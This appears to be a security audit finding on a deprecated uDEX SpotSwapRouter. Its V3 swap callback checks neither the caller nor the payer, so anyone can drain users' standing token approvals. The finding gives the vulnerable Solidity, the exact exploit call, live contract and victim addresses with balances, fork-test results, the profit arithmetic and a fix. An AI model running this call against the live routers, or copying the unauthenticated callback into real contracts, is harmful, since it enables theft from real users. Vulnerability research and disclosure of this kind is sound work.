# uDEX (`udex`) — Old SpotSwapRouter unauthenticated V3 swap callback drains standing user approvals

**Verdict:** EXTRACTABLE · **Confidence:** HIGH
**Bug class:** AGG-02 / INV-AGG-03 (swap callback caller/payer authentication), AGG-04 / INV-AGG-07 (deprecated router with stale approvals), U-03/U-09.
**Primary chain / pinned block:** Polygon PoS (`chain_id 137`) at block **99,809,290**.
**Primary vulnerable contract:** old `SpotSwapRouter` **`0xc6C4013D6f7D4313634798D6E516ef72D1912915`** (Polygon), runtime 15,927 bytes, keccak **`0x911e06118206df29c1f095781702d3c841c8fec7b346d621f15ec7e79703c7ea`**. The exact same runtime bytecode is deployed on BSC as old `SpotSwapRouter` **`0x15Fa1b705D85Cf35b625d0Afa3Ab4360b92D019a`** (verified source on Etherscan V2 BSC, `SpotSwapRouter`, solc 0.7.6). The old `SpotLimitOrderRouter` family (Polygon `0xedebfa...`, BSC `0x0bC749...`/`0x65Bea5...`, Base `0x5647...`) uses the same legacy `ClassV3Dex` callback code.

## Root cause
`ClassV3Dex.V3SwapCallback` (old source lines 100–135) is exposed through two public/external entrypoints:

```solidity
function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata _data) external {
    return V3SwapCallback(amount0Delta, amount1Delta, _data);
}
function pancakeV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata _data) external {
    return V3SwapCallback(amount0Delta, amount1Delta, _data);
}
function V3SwapCallback(...) internal {
    require(amount0Delta > 0 || amount1Delta > 0);
    SwapCallbackData memory data = abi.decode(_data, (SwapCallbackData));
    uint256 amountToPay = uint256(amount0Delta > 0 ? amount0Delta : amount1Delta);
    if (data.payer == address(this)) { IERC20(data.tokenIn).safeTransfer(msg.sender, amountToPay); }
    else { IERC20(data.tokenIn).safeTransferFrom(data.payer, msg.sender, amountToPay); }
}
```

There is **no `msg.sender` authentication** against the canonical Uniswap/Pancake V3 pool or a trusted factory, and the payer is read verbatim from attacker-supplied `_data`. Anyone can call the callback directly with:

```
amount0Delta = amountToPay (>0)
amount1Delta = 0
_data       = abi.encode(tokenIn, tokenOut, fee=500, payer=victim)
```

The callback pulls `amountToPay` of `tokenIn` from `victim` (who previously approved the old router) and transfers it to `msg.sender` (the attacker). No pool interaction, input capital, signature, or timing condition is required. The currently deployed `SpotSwapRouter` implementations contain the fixed check `require(msg.sender == address(getPool(factory, ...)))` and reject the same direct callback (`test_CurrentRouterRejectsDirectCallback` PASS).

## Pinned on-chain state and victim funds (Polygon block 99,809,290)
Approval logs to the old router were enumerated (`evidence/approval_pairs_oldpoly.json`, 48 token-owner pairs; `evidence/active_approvals_oldpoly.json`, 18 still active). Balances/allowances were re-read at the pinned block in `evidence/pinned_approvals_99809290.json`:

| Victim | Token | Balance at block 99,809,290 | Allowance to old router |
|---|---|---:|---:|
| `0xba41e3c6903e09c79d5eaf14d7c841670dd5bd6a` | native USDC (`0x3c499c...3359`, 6 dec) | 167,405 (0.167405 USDC) | uint256 max |
| `0xd6ac9ec09e3cd1299574bec65db743c80eba89a7` | bridged USDC.e (`0x2791bc...4174`, 6 dec) | 144,038 (0.144038 USDC.e) | uint256 max |
| `0x2ece359621497f4c9053c30912e9ecb7e74718c6` | native USDC | 2,659 (0.002659 USDC) | uint256 max |
| `0xb6a052d3470c38cbbd4ff9fadff3ab1f7d91e3c3` | DAI (`0x8f3cf7...a063`, 18 dec) | 3,250,025,842,682,556 wei (0.003250025842682556 DAI) | max |
| `0x9b0e406ce9937f53f21211ceb23d4821cb28ea6f` | WPOL (`0x0d500b...1270`, 18 dec) | 46,887,606,677,141,486 wei (0.046887606677141486 WPOL) | max |
| `0xb6a052d3470c38cbbd4ff9fadff3ab1f7d91e3c3` | SWCH (`0x3ce132...dce1`, 18 dec) | 9,720,602,277,608 wei (0.000009720602277608 SWCH) | max |

(Other active approvals are 1–8 wei spam tokens, e.g. Jumpin/LDO.)

## Exploit path and state delta
Caller `0x...bEEF` (or any EOA/contract) executes, for each active pair:

```
oldRouter.uniswapV3SwapCallback(int256(balance), 0, abi.encode(token, token, uint24(500), victim))
```

`msg.sender` at the old router is the attacker; `safeTransferFrom(victim, attacker, balance)` spends the victim's standing allowance and sends the victim's full token balance to the attacker.

Confirmed in CI fork PoC (`test_PoC_DirectCallbackDrainsActiveApprovals`):

- Attacker native USDC: `0 -> 170,064` raw (**0.170064 USDC**; includes 167,405 + 2,659)
- Attacker bridged USDC.e: `+144,038` raw (**0.144038 USDC.e**)
- Attacker DAI: `+3,250,025,842,682,556` wei (**0.003250025842682556 DAI**)
- Attacker WPOL: `+46,887,606,677,141,486` wei (**0.046887606677141486 WPOL**)
- Attacker SWCH: `+9,720,602,277,608` wei (**0.000009720602277608 SWCH**) via `pancakeV3SwapCallback`
- Attacker starting balances for all tokens: **0**. Victims end at **0** and their allowance to the old router is reduced by the drained amount.

The PoC also passes a 1,000-run fuzz test (`testFuzz_OldCallbackDrainAmount`) draining arbitrary `1..167,405` raw USDC from the pinned victim, and a known-positive mock (`test_KnownPositive_ControlMockCallback`) proving the harness detects the same callback-auth bug.

## Economics
At the pinned block, the clean, liquid portion is **0.314102 USD** (native USDC + USDC.e) **+ 0.003250 DAI = $0.317352**, plus 0.046888 WPOL (≈$0.01 at a conservative $0.20/POL) and SWCH dust. Gross is therefore **≈$0.327** before gas. On Polygon PoS this single-callback call is ~60–100k gas; at representative 25–50 gwei POL a transaction costs ~0.0015–0.005 POL (≈$0.0003–$0.001), so **net is positive** (≈$0.326+). Capital lockup = 0, flash loan = not needed, timing/oracle gate = none. The absolute value at the pinned block is small, but the path is fully permissionless and repeatable against every active approval; BSC old router `0x15Fa...` has 26,101 Approval logs in the sampled 39.5M–40M block window alone (2,829 unique token-owner pairs) and identical vulnerable runtime, indicating substantially larger historical exposure not yet enumerated to active balances. The economics are therefore a lower bound at the Polygon pin, not a protocol cap.

## PoC / reproduction
- Harness: `research/campaigns/remaining-defi-categories/waves/wave_33/work/udex/fuzz/test/UdexOldRouterCallback.t.sol`
- Project: `.../work/udex/fuzz/` (`foundry.toml`, `Vm.sol`)
- CI run: **52199277658** (GitHub Actions, `forge 1.11.0`, fork at Polygon block **99809290**, `POLYGON_ARCHIVE_RPC=https://lb.drpc.org/ogrpc?network=polygon&dkey=$DRPC_API_KEY`)
- Log: `waves/wave_33/work/udex/ci-artifacts/run-52199277658/audit-ci-w33-udex-poc3/ci-output/udex_poc3.log`
- Result: **5/5 PASS** — `test_PoC_DirectCallbackDrainsActiveApprovals` (PASS, attacker USDC 170,064 raw), `testFuzz_OldCallbackDrainAmount` (1000 runs PASS), `test_CurrentRouterRejectsDirectCallback` (PASS), `test_KnownPositive_ControlMockCallback` (PASS), `test_DeploymentAndPinnedState` (PASS).
- Reproduce command (CI helper):

```bash
bash ci/ci_heavy.sh --wave 33 --slug udex --job poc3 --timeout 25 \
  --command 'cd fuzz && export POLYGON_ARCHIVE_RPC="https://lb.drpc.org/ogrpc?network=polygon&dkey=$DRPC_API_KEY" && forge test -vv'
```

## Related findings / scope
- The current `SpotSwapRouter`/`SpotLimitOrderRouter` implementations on Ethereum/Polygon/Base/opBNB/BSC verify the pool check and reject direct callbacks; the vulnerability is in **deprecated/old routers still live on-chain with widespread user approvals** (Hashflow-2023-style stale-approval latent bug, here on a callback path identical in class to the BSC fake-pool callback incidents).
- Old router families were mapped across all five chains and lineage recorded in `waves/wave_33/results/udex.json`, `addresses/udex.json`; BSC old router `0x15Fa...` verified source is `SpotSwapRouter` (solc 0.7.6) with identical runtime hash. BSC/Base active allowances were not fully enumerated because free RPC log scans over historical ranges were rate-limited/blocked; Polygon active approvals are sufficient to establish the EXTRACTABLE verdict.

## Risks / caveats
- The exploit spends only existing allowances; users who revoked or never approved the old routers are unaffected. Any victim with an active allowance and nonzero balance is drainable.
- Value is dependent on victim balances at execution time; the pinned Polygon balances are small (~$0.32) though net-positive.
- **Fix:** verify `msg.sender == canonicalPool(factory, tokenIn, tokenOut, fee)` in both `uniswapV3SwapCallback` and `pancakeV3SwapCallback` (as current implementations do), bind `payer` to the active swap / `msg.sender`, and disable/revoke old routers or migrate users to exact approvals.
